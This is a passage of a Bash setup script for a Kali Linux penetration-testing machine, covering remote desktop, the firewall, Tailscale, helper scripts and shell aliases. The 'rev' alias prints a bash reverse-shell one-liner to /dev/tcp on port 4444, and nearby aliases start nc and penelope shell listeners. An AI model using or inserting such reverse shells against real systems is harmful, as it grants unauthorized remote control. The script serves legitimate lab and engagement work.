  chown "$REAL_USER:" "$REAL_HOME/.xsession"
  usermod -aG ssl-cert xrdp 2>/dev/null || true
  systemctl enable --now xrdp ssh >>"$LOG" 2>&1 && ok "SSH + XRDP enabled and started"

  # KasmVNC (browser GUI on :8444, reachable via Tailscale or SSH tunnel)
  if dpkg -s kasmvncserver &>/dev/null && [[ "${FORCE:-0}" != 1 ]]; then
    ok "KasmVNC already installed"
  else
    local arch kasm_deb=/tmp/kasmvnc.deb downloaded=0
    arch=$(dpkg --print-architecture)
    rm -f "$kasm_deb"

    if [[ -n "$KASM_VER" && "$KASM_VER" != "latest" ]]; then
      local url="https://github.com/kasmtech/KasmVNC/releases/download/v${KASM_VER}/kasmvncserver_kali_kali-rolling_${KASM_VER}_${arch}.deb"
      if run "download KasmVNC v${KASM_VER}" curl -fsSL -o "$kasm_deb" "$url"; then
        downloaded=1
      else
        warn "Pinned KasmVNC v${KASM_VER} URL failed, falling back to latest GitHub release"
        rm -f "$kasm_deb"
      fi
    fi

    if (( ! downloaded )); then
      if FORCE=1 gh_latest kasmtech/KasmVNC "kasmvncserver_kali_kali-rolling_.*_${arch}\\.deb$" "$kasm_deb" \
         || FORCE=1 gh_latest kasmtech/KasmVNC "kasmvncserver_bookworm_.*_${arch}\\.deb$" "$kasm_deb"; then
        downloaded=1
      fi
    fi

    if (( downloaded )) && [[ -s "$kasm_deb" ]]; then
      run "install KasmVNC" apt-get install "${APT_OPTS[@]}" "$kasm_deb" || { err "KasmVNC install failed"; rm -f "$kasm_deb"; return 1; }
      rm -f "$kasm_deb"
      ok "KasmVNC installed"
    else
      warn "KasmVNC download failed. Check https://github.com/kasmtech/KasmVNC/releases and adjust KASM_VER."
    fi
  fi

  usermod -aG ssl-cert "$REAL_USER" 2>/dev/null || true
  warn "KasmVNC: run 'vncserver' ONCE as $REAL_USER to set the web UI user/password (listens on :8444)."
  warn "Headless XRDP: do NOT stay logged in locally at the physical monitor (causes a black RDP screen)."
}

# ---------------------------------------------------------------- firewall
mod_firewall() {
  info "== firewall: UFW (mode: $FIREWALL_MODE) =="
  apt_install ufw || return 1

  ufw --force reset >>"$LOG" 2>&1
  ufw default deny incoming >>"$LOG" 2>&1
  ufw default allow outgoing >>"$LOG" 2>&1

  # SSH fallback from LAN (never locked out even if Tailscale is offline)
  ufw allow from "$LAN_SUBNET" to any port 22 proto tcp >>"$LOG" 2>&1
  # Allow all traffic over the encrypted Tailscale mesh interface
  ufw allow in on tailscale0 >>"$LOG" 2>&1 || true

  if [[ "$UFW_ALLOW_TUN0" == 1 ]]; then
    ufw allow in on tun0 >>"$LOG" 2>&1 || true
    ok "UFW: incoming traffic allowed on tun0 (pentest VPN)"
  fi

  if [[ "$FIREWALL_MODE" == "minimal" ]]; then
    ufw allow from "$LAN_SUBNET" to any port 3389 proto tcp >>"$LOG" 2>&1
    ufw allow from "$LAN_SUBNET" to any port 8444 proto tcp >>"$LOG" 2>&1
    if [[ "$CAIDO_SERVICE" == 1 ]]; then
      ufw allow from "$LAN_SUBNET" to any port "$CAIDO_PORT" proto tcp >>"$LOG" 2>&1
    fi
    warn "minimal: RDP (3389), KasmVNC (8444), and Caido ($CAIDO_PORT) are open to $LAN_SUBNET."
  else
    ok "zerotrust: GUI/proxy ports (3389, 8444, $CAIDO_PORT) blocked on LAN. Use Tailscale IP or SSH tunnel."
  fi

  ufw --force enable >>"$LOG" 2>&1
  ufw status verbose | tee -a "$LOG"
}

# ---------------------------------------------------------------- tailscale
mod_tailscale() {
  info "== tailscale: WireGuard mesh VPN + Web-SSH =="
  if command -v tailscale &>/dev/null; then
    ok "Tailscale already installed"
  else
    run "install Tailscale" bash -c 'curl -fsSL https://tailscale.com/install.sh | sh' || { err "Tailscale install failed"; return 1; }
  fi

  systemctl enable --now tailscaled >>"$LOG" 2>&1 || true

  if tailscale ip -4 &>/dev/null; then
    tailscale set --ssh >>"$LOG" 2>&1 || true
    ok "Tailscale already authenticated (--ssh enabled). IPv4: $(tailscale ip -4)"
  elif [[ -t 0 && -t 1 ]]; then
    info "Tailscale will now print a login link. Open it in your browser to authenticate this machine."
    tailscale up --ssh || { err "tailscale up failed"; return 1; }
    ok "Tailscale connected. IPv4: $(tailscale ip -4 2>/dev/null || echo 'unknown')"
  else
    warn "Non-interactive terminal: run 'sudo tailscale up --ssh' manually to authenticate."
  fi
}

# ---------------------------------------------------------------- extras
mod_extras() {
  info "== extras: shell, tmux, folders, helpers =="

  # --- engagement layout (as in guide 00.0)
  as_user mkdir -p "$REAL_HOME"/engagements/{htb,thm,oscp,clients}

  # --- helper scripts
  cat > /usr/local/bin/newbox <<'EOF'
#!/usr/bin/env bash
# newbox <platform> <name> [ip]  ->  folders, notes template, optional /etc/hosts entry
set -e
[[ $# -lt 2 ]] && { echo "usage: newbox <htb|thm|oscp|clients> <name> [ip]"; exit 1; }
d=~/engagements/$1/$2
mkdir -p "$d"/{recon,loot,loot_sensitive,exploits,notes,www}
[[ -f "$d/notes/notes.md" ]] || cat > "$d/notes/notes.md" <<N
# $2  ($1)
- IP: ${3:-?}
- Start: $(date '+%F %R')

## Ports / Services
## Foothold
## Privesc
## Creds
| User | Pass/Hash | Found where | Valid where |
|---|---|---|---|
## Flags
N
[[ -n "${3:-}" ]] && echo "export IP=$3" > "$d/.env" && sudo addhost "$3" "${2,,}.${1,,}"
echo "$d"
EOF

  cat > /usr/local/bin/addhost <<'EOF'
#!/usr/bin/env bash
# addhost <ip> <host> [host...]   |  addhost --clean   (removes all entries added by addhost)
set -e
M="# kali-setup-addhost"
if [[ "${1:-}" == --clean ]]; then sed -i "/$M\$/d" /etc/hosts; echo "[+] cleaned up"; exit 0; fi
[[ $# -lt 2 ]] && { echo "usage: addhost <ip> <host...> | --clean"; exit 1; }
ip=$1; shift
for h in "$@"; do
  if grep -qE "[[:space:]]$h([[:space:]]|\$)" /etc/hosts; then
    sed -i -E "/[[:space:]]$h([[:space:]]|\$)/d" /etc/hosts
  fi
done
echo "$ip $* $M" >> /etc/hosts
echo "[+] $ip -> $*"
EOF

  cat > /usr/local/bin/timesync-dc <<'EOF'
#!/usr/bin/env bash
# timesync-dc <dc-ip>  ->  sync clock to the DC (Kerberos: KRB_AP_ERR_SKEW)
[[ -z "${1:-}" ]] && { echo "usage: timesync-dc <dc-ip>   |  timesync-dc --restore"; exit 1; }
if [[ $1 == --restore ]]; then sudo timedatectl set-ntp true; echo "[+] NTP back on"; exit 0; fi
sudo timedatectl set-ntp false
sudo ntpdate -u "$1" || sudo rdate -n "$1"
EOF

  cat > /usr/local/bin/caido-serve <<EOF
#!/usr/bin/env bash
# caido-serve [port]      -> start Caido CLI manually on 127.0.0.1:<port> (default ${CAIDO_PORT})
# caido-serve --ts [port] -> start Caido CLI manually on your Tailscale IP:<port>
set -euo pipefail
command -v caido-cli &>/dev/null || { echo "[-] caido-cli not installed (sudo apt install caido-cli)"; exit 1; }

bind="127.0.0.1"
port="${CAIDO_PORT}"
if [[ "\${1:-}" == "--ts" ]]; then
  bind=\$(tailscale ip -4 2>/dev/null | head -n1 || true)
  [[ -n "\$bind" ]] || { echo "[-] Tailscale is not connected (refusing to bind to 0.0.0.0)"; exit 1; }
  port="\${2:-${CAIDO_PORT}}"
elif [[ "\${1:-}" == "-h" || "\${1:-}" == "--help" ]]; then
  echo "usage: caido-serve [port] | caido-serve --ts [port]"
  exit 0
elif [[ -n "\${1:-}" ]]; then
  port="\$1"
fi

echo "[+] Starting caido-cli on http://\${bind}:\${port} (Ctrl+C to stop)"
if [[ "\$bind" == "127.0.0.1" ]]; then
  echo "[*] Connect via SSH tunnel: ssh -L \${port}:127.0.0.1:\${port} kali-server"
fi
exec caido-cli --listen "\${bind}:\${port}" --no-open
EOF

  cat > /usr/local/bin/kalihelp <<'EOF'
#!/usr/bin/env bash
# kalihelp [filter]  ->  lists all helpers and aliases installed by kali-setup
B=$'\e[1;34m'; G=$'\e[32m'; D=$'\e[2m'; N=$'\e[0m'
row() { printf "  ${G}%-34s${N} %s\n" "$1" "$2"; }
{
echo "${B}Helpers${N}"
row "newbox <platform> <name> [ip]"   "box folder + notes.md template (+ /etc/hosts entry)"
row "addhost <ip> <host...>"          "add/replace /etc/hosts entries"
row "addhost --clean"                 "remove all entries added by addhost"
row "timesync-dc <dc-ip>"             "sync clock to DC (Kerberos clock skew)"
row "timesync-dc --restore"           "turn NTP back on"
row "sudo burp-cert"                  "fetch Burp CA, install for Firefox + system"
row "caido-serve [--ts] [port]"       "start Caido CLI manually (127.0.0.1 or Tailscale IP)"
row "kalihelp [filter]"               "this overview"
echo
echo "${B}Aliases${N}"
row "myip / tun0 / ts0"               "show tun0 + tailscale0 + LAN IP / individual IPs"
row "serve"                           "HTTP server :8000 in current dir, prints URL"
row "serve-priv"                      "HTTP server in /opt/privesc"
row "smbserve"                        "impacket SMB share 'share' (user a / pass a)"
row "listen <port>"                   "rlwrap nc listener"
row "pen"                             "penelope shell handler"
row "rev"                             "print bash reverse shell to tun0:4444"
row "nmapq / nmapa"                   "quick -sC -sV scan / all ports"
row "cdb"                             "cd into last used box folder"
row "peas"                            "list privesc tools"
row "vpn <file.ovpn>"                 "start OpenVPN"
echo
echo "${B}Remote Server / Docker${N}"
row "systemctl status caido"          "check auto-started Caido CLI daemon (journalctl -u caido)"
row "vncserver"                       "start KasmVNC web desktop on :8444 (SSH tunnel)"
row "tailscale ip -4"                 "show Tailscale IPv4 address"
row "sudo ufw status verbose"         "inspect active UFW firewall rules"
row "docker compose up -d / down"     "start/stop Compose v2 project in current dir"
row "exegol start <name> full"        "start an isolated Exegol pentest container"
echo
echo "${B}Folders${N}"
row "/opt/privesc/{linux,windows}"    "linPEAS, winPEAS, pspy, potatoes, Ghostpack ..."
row "/opt/pivot"                      "ligolo-ng agents, chisel"
row "/opt/ad /opt/web"                "SharpHound, kerbrute, jwt_tool, SSTImap ..."
row "/opt/webshells /opt/SecLists ..." "symlinks to /usr/share (ls -l /opt | grep '\->')"
row "~/engagements/<platform>/<box>"  "box folders created by newbox"
} | if [[ -n "${1:-}" ]]; then grep -i --color=never -e "$1" -e $'\e\[1;34m'; else cat; fi
echo "${D}Log of the setup run: /var/log/kali-setup.log${N}"
EOF
  chmod +x /usr/local/bin/{newbox,addhost,timesync-dc,caido-serve,kalihelp}

  # --- shell aliases (zsh + bash)
  local rc block
  block=$(cat <<'EOF'
export PATH="$PATH:$HOME/.local/bin:$HOME/go/bin"
export HISTSIZE=100000 SAVEHIST=100000
tun0() { ip -4 -o addr show tun0 2>/dev/null | awk '{print $4}' | cut -d/ -f1; }
ts0()  { ip -4 -o addr show tailscale0 2>/dev/null | awk '{print $4}' | cut -d/ -f1; }
alias myip='echo "tun0: $(tun0)  ts0: $(ts0)  lan: $(ip -4 -o route get 1.1.1.1 2>/dev/null | awk "{for(i=1;i<=NF;i++) if(\$i==\"src\") print \$(i+1)}")"'
alias serve='echo "http://$(tun0):8000/"; python3 -m http.server 8000'
alias serve-priv='cd /opt/privesc && serve'
alias smbserve='impacket-smbserver share . -smb2support -username a -password a'
alias listen='rlwrap -cAr nc -lvnp'
alias pen='penelope'
alias nmapq='nmap -sC -sV -oA nmap/initial'
alias nmapa='sudo nmap -p- --min-rate 5000 -oA nmap/allports'
alias vpn='sudo openvpn --config'
alias peas='ls /opt/privesc/linux /opt/privesc/windows'
alias rev='echo "bash -c \"bash -i >& /dev/tcp/$(tun0)/4444 0>&1\""'
alias cdb='cd "$(ls -td ~/engagements/*/*/ 2>/dev/null | head -1)"'
EOF
)
  for rc in "$REAL_HOME/.zshrc" "$REAL_HOME/.bashrc"; do
    [[ -f "$rc" ]] || as_user touch "$rc"
    append_once "$rc" "kali-setup aliases" "$block"
  done

  # --- tmux config
  [[ -f "$REAL_HOME/.tmux.conf" ]] || cat > "$REAL_HOME/.tmux.conf" <<'EOF'
set -g mouse on
set -g history-limit 100000
set -g base-index 1
setw -g pane-base-index 1
set -g status-right '#(ip -4 -o addr show tun0 2>/dev/null | awk "{print \$4}") | %H:%M'
bind | split-window -h -c "#{pane_current_path}"
bind - split-window -v -c "#{pane_current_path}"
EOF
  chown "$REAL_USER:" "$REAL_HOME/.tmux.conf" "$REAL_HOME/.zshrc" "$REAL_HOME/.bashrc" 2>/dev/null

  # --- disable screen lock / power saving (annoying in VMs)
  if command -v xfconf-query &>/dev/null && pgrep -u "$REAL_USER" xfce4-session &>/dev/null; then
    local bus; bus="unix:path=/run/user/$(id -u "$REAL_USER")/bus"
    as_user env DBUS_SESSION_BUS_ADDRESS="$bus" xfconf-query -c xfce4-power-manager -p /xfce4-power-manager/dpms-enabled -n -t bool -s false 2>/dev/null
    as_user env DBUS_SESSION_BUS_ADDRESS="$bus" xfconf-query -c xfce4-screensaver -p /saver/enabled -n -t bool -s false 2>/dev/null
    as_user env DBUS_SESSION_BUS_ADDRESS="$bus" xfconf-query -c xfce4-screensaver -p /lock/enabled -n -t bool -s false 2>/dev/null
  fi

  # --- time: NTP on (timesync-dc turns it off when needed)
  timedatectl set-ntp true 2>/dev/null

  ok "Extras done: newbox, addhost, timesync-dc, kalihelp, aliases, tmux. Run 'kalihelp' for an overview."
}

# ================================================================== CLI
usage() {
  cat <<EOF
kali-setup.sh v$SCRIPT_VERSION
  --profile <p>   select preset: vm (default), server (headless/remote server), all
  --only a,b      run only these modules
  --skip a,b      skip these modules (can be combined with --profile)
  --list          list profiles and modules

Profiles:
  vm:     ${VM_MODULES[*]}
  server: ${SERVER_MODULES[*]}
  all:    ${ALL_MODULES[*]}
EOF
}

ORIG_ARGS=("$@")
PROFILE="$DEFAULT_PROFILE"
ONLY_ARG=""
SKIP_ARG=""
while [[ $# -gt 0 ]]; do
  case $1 in
    --profile) [[ $# -ge 2 ]] || { echo "Missing value for $1"; usage; exit 1; }; PROFILE=$2; shift 2 ;;
    --only)    [[ $# -ge 2 ]] || { echo "Missing value for $1"; usage; exit 1; }; ONLY_ARG=$2; shift 2 ;;
    --skip)    [[ $# -ge 2 ]] || { echo "Missing value for $1"; usage; exit 1; }; SKIP_ARG=$2; shift 2 ;;
    --list|-h|--help) usage; exit 0 ;;
    *) echo "Unknown option: $1"; usage; exit 1 ;;
  esac
done

if [[ $EUID -ne 0 ]]; then
  echo "Please run with sudo: sudo $0 ${ORIG_ARGS[*]}"; exit 1
fi

case "$PROFILE" in
  vm)         SELECTED=("${VM_MODULES[@]}") ;;
  server|rig) SELECTED=("${SERVER_MODULES[@]}") ;;
  all)        SELECTED=("${ALL_MODULES[@]}") ;;
  *)          err "Unknown profile: $PROFILE (expected: vm, server, all)"; exit 1 ;;
esac

if [[ -n "$ONLY_ARG" ]]; then
  IFS=, read -ra SELECTED <<< "$ONLY_ARG"
fi

if [[ -n "$SKIP_ARG" ]]; then
  IFS=, read -ra SK <<< "$SKIP_ARG"
  FILTERED=()
  for m in "${SELECTED[@]}"; do
    [[ " ${SK[*]} " == *" $m "* ]] || FILTERED+=("$m")
  done
  SELECTED=("${FILTERED[@]}")
fi

echo "=== kali-setup $(date '+%F %T') user=$REAL_USER profile=$PROFILE modules=${SELECTED[*]} ===" >> "$LOG"
TOTAL=${#SELECTED[@]}; N=0; T0=$SECONDS
echo "${C_BOLD}kali-setup v$SCRIPT_VERSION${C_0}  user=$REAL_USER  profile=$PROFILE  modules: ${SELECTED[*]}"
echo "${C_D}Full log: $LOG  (live: sudo tail -f $LOG)${C_0}"
for m in "${SELECTED[@]}"; do
  N=$((N + 1)); MT=$SECONDS
  echo
  echo "${C_BOLD}${C_B}======== [$N/$TOTAL] $m ========${C_0}"
  if declare -F "mod_$m" >/dev/null; then
    "mod_$m" || { FAILED+=("$m"); err "Module $m finished with errors"; }
    echo "${C_D}    module $m took $((SECONDS - MT))s${C_0}"
  else
    err "Unknown module: $m"
  fi
done

echo
info "Total runtime: $(( (SECONDS - T0) / 60 ))m $(( (SECONDS - T0) % 60 ))s"
if ((${#FAILED[@]})); then err "Errors in: ${FAILED[*]}  (details: $LOG)"; else ok "All done. Log: $LOG"; fi

if [[ " ${SELECTED[*]} " == *" remote "* || " ${SELECTED[*]} " == *" docker "* || " ${SELECTED[*]} " == *" tailscale "* ]]; then
  warn "Next steps (Remote / Headless Server):"
  warn "  1. Reboot or re-login (docker group), then test: docker run --rm hello-world"
  warn "  2. As $REAL_USER, run 'vncserver' once (sets KasmVNC password, port 8444)"
  warn "  3. Headless operation: do NOT leave a user logged in on the physical console (causes black RDP)"
  warn "  4. Set up the client SSH key & AI-agent bridge (see docs/remote-server.md)"
else
  warn "Now: REBOOT, then take a snapshot 'Clean - $(date +%F)'."
fi
